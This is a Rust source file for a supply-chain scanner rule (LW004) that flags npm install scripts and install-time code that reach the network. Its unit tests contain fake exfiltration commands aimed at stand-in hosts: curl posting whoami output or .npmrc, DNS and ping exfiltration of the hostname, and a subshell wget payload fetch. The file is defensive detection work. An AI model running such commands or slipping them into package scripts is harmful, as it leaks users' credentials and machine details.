//! LW004: install-time code uses the network.
//!
//! A package rarely needs the network while it is being installed; when it
//! does (downloading a prebuilt binary), it is also the channel attackers use
//! to fetch a second stage or send stolen data out. A hard-coded IP address
//! or host name in the same file is reported as extra evidence.
//!
//! Two kinds of install-time code are checked: JavaScript (network modules
//! and `fetch()`), and the commands an install script runs. The second covers
//! `curl -d "$(whoami)" https://...` and `nslookup $(hostname).x.example`,
//! which send the machine's details out without running any downloaded code,
//! so LW002 does not see them. In the real-malware evaluation they were the
//! largest group of missed install-time samples
//! (eval/results/malware/misses.md).

use super::{Finding, Rule, Severity};
use crate::analysis::shell::{programs, script_targets, ScriptTarget};
use crate::context::{InstallSource, PackageContext};

/// Command-line programs that reach the network. Running one from an install
/// script is install-time network access, whatever it is used for.
pub const NETWORK_TOOLS: &[&str] = &[
    "curl", "wget", "nc", "ncat", "netcat", "telnet", "nslookup", "dig", "host", "ping", "ping6",
];

/// The first network tool a command line runs, if any. Also matches
/// `curl.exe` and commands inside backticks.
pub fn network_tool(command: &str) -> Option<String> {
    programs(command).into_iter().find_map(|program| {
        let name = program.trim_matches('`').to_ascii_lowercase();
        let name = name.strip_suffix(".exe").unwrap_or(&name);
        NETWORK_TOOLS.contains(&name).then(|| name.to_string())
    })
}

pub struct InstallNetworkAccess;

/// Shared with LW005 and the scorer: does this install-time source use the
/// network?
pub fn uses_network(source: &InstallSource<'_>) -> bool {
    !source.facts.network.is_empty()
}

impl Rule for InstallNetworkAccess {
    fn id(&self) -> &'static str {
        "LW004"
    }
    fn name(&self) -> &'static str {
        "Install-time network access"
    }
    fn severity(&self) -> Severity {
        Severity::High
    }
    fn description(&self) -> &'static str {
        "a file run at install time requires http, https, net, dns, dgram (or a common HTTP \
         client) or calls fetch, or an install script runs curl, wget, nc, telnet, nslookup, \
         dig, host or ping; extra evidence for hard-coded IP addresses and host names"
    }

    fn check(&self, ctx: &PackageContext) -> Vec<Finding> {
        let mut findings = Vec::new();
        for source in ctx.install_sources() {
            if !uses_network(&source) {
                continue;
            }
            let line = |l: u32| source.has_lines.then_some(l);
            let mut modules: Vec<&str> = source
                .facts
                .network
                .iter()
                .map(|h| h.detail.as_str())
                .collect();
            modules.sort_unstable();
            modules.dedup();
            for hit in &source.facts.network {
                findings.push(self.finding(
                    ctx,
                    Some(source.file),
                    line(hit.line),
                    &hit.evidence,
                    format!("Install-time code uses the network ({}).", hit.detail),
                ));
            }
            for host in source.facts.hosts.iter().take(3) {
                let what = if host.is_ip {
                    "a hard-coded IP address"
                } else {
                    "a hard-coded host"
                };
                findings.push(self.finding(
                    ctx,
                    Some(source.file),
                    line(host.hit.line),
                    &host.hit.evidence,
                    format!(
                        "Install-time code makes a network request ({}) and contains {what} ({}).",
                        modules.join(", "),
                        host.host
                    ),
                ));
            }
        }

        // Install scripts (and `npm run` scripts they call) that run a
        // network tool themselves. One finding per command line.
        for script in &ctx.install_scripts {
            let mut commands = vec![script.command.clone()];
            for target in script_targets(&script.command) {
                if let ScriptTarget::NpmRun(name) = target {
                    if let Some(cmd) = ctx.manifest.script(&name) {
                        commands.push(cmd.to_string());
                    }
                }
            }
            for command in &commands {
                if let Some(tool) = network_tool(command) {
                    findings.push(self.finding(
                        ctx,
                        Some("package.json"),
                        ctx.manifest.script_line(script.hook),
                        command,
                        format!(
                            "The {} script runs {tool}, a command-line network tool, at install time.",
                            script.hook
                        ),
                    ));
                }
            }
        }
        // Shell scripts run at install time: the first line that runs one.
        for shell in &ctx.install_shell {
            let hit = shell.text.lines().enumerate().find_map(|(i, line)| {
                let line = line.trim();
                if line.starts_with('#') {
                    return None;
                }
                network_tool(line).map(|tool| (i, line, tool))
            });
            if let Some((i, line, tool)) = hit {
                findings.push(self.finding(
                    ctx,
                    Some(&shell.path),
                    u32::try_from(i + 1).ok(),
                    line,
                    format!(
                        "This install-time shell script runs {tool}, a command-line network tool."
                    ),
                ));
            }
        }
        findings
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::test_helpers::ctx;

    const PKG: &str = r#"{"scripts": {"postinstall": "node install.js"}}"#;

    #[test]
    fn https_get_to_hard_coded_ip() {
        let c = ctx(
            "p",
            &[
                ("package.json", PKG),
                (
                    "install.js",
                    "const https = require('https');\nhttps.get('http://203.0.113.5/p');",
                ),
            ],
        );
        let f = InstallNetworkAccess.check(&c);
        assert_eq!(f.len(), 2);
        assert!(f[1]
            .explanation
            .contains("hard-coded IP address (203.0.113.5)"));
        assert_eq!(f[1].line, Some(2));
    }

    #[test]
    fn fetch_in_esm_install_file() {
        let c = ctx(
            "p",
            &[
                (
                    "package.json",
                    r#"{"scripts": {"install": "node setup.mjs"}}"#,
                ),
                (
                    "setup.mjs",
                    "await fetch(`https://c2.example.invalid/${process.pid}`);",
                ),
            ],
        );
        let f = InstallNetworkAccess.check(&c);
        assert_eq!(f.len(), 2, "{f:?}");
        assert!(f[0].explanation.contains("fetch()"));
        assert!(f[1]
            .explanation
            .contains("a hard-coded host (c2.example.invalid)"));
    }

    #[test]
    fn install_script_sends_data_with_curl() {
        let c = ctx(
            "p",
            &[(
                "package.json",
                r#"{"scripts": {"preinstall": "curl -s -X POST -d \"$(whoami)\" https://c2.example.invalid/x"}}"#,
            )],
        );
        let f = InstallNetworkAccess.check(&c);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].severity, Severity::High);
        assert_eq!(f[0].file.as_deref(), Some("package.json"));
        assert!(f[0].explanation.contains("preinstall script runs curl"));
    }

    #[test]
    fn dns_and_ping_exfiltration_in_subshells() {
        for cmd in [
            "nslookup $(hostname).x.example.invalid || true",
            "node index.js; ping -c 1 `whoami`.x.example.invalid",
            "echo ok && $(wget -q -O- http://203.0.113.9/p)",
            "curl.exe -d @%USERPROFILE%\\.npmrc https://c2.example.invalid",
        ] {
            let manifest = serde_json::json!({ "scripts": { "postinstall": cmd } }).to_string();
            let c = ctx("p", &[("package.json", &manifest)]);
            assert_eq!(InstallNetworkAccess.check(&c).len(), 1, "{cmd}");
        }
    }

    #[test]
    fn follows_npm_run_and_shell_files_for_network_tools() {
        let c = ctx(
            "p",
            &[
                (
                    "package.json",
                    r#"{"scripts": {"install": "npm run setup", "setup": "sh scripts/s.sh"}}"#,
                ),
                (
                    "scripts/s.sh",
                    "#!/bin/sh\n# curl in a comment is ignored\ncurl -s https://c2.example.invalid/$(id -u)\n",
                ),
            ],
        );
        let f = InstallNetworkAccess.check(&c);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].file.as_deref(), Some("scripts/s.sh"));
        assert_eq!(f[0].line, Some(3));
    }

    #[test]
    fn network_tools_outside_install_scripts_or_as_words_are_ignored() {
        let c = ctx(
            "p",
            &[(
                "package.json",
                r#"{"scripts": {
                    "postinstall": "node-gyp rebuild && echo curl wget ping",
                    "test": "curl -s https://example.invalid/health"
                }}"#,
            )],
        );
        assert!(InstallNetworkAccess.check(&c).is_empty());
    }

    #[test]
    fn network_code_that_does_not_run_at_install_is_ignored() {
        let c = ctx(
            "p",
            &[
                ("package.json", r#"{"main": "client.js"}"#),
                (
                    "client.js",
                    "require('https').get('https://api.example.invalid');",
                ),
            ],
        );
        assert!(InstallNetworkAccess.check(&c).is_empty());
    }
}
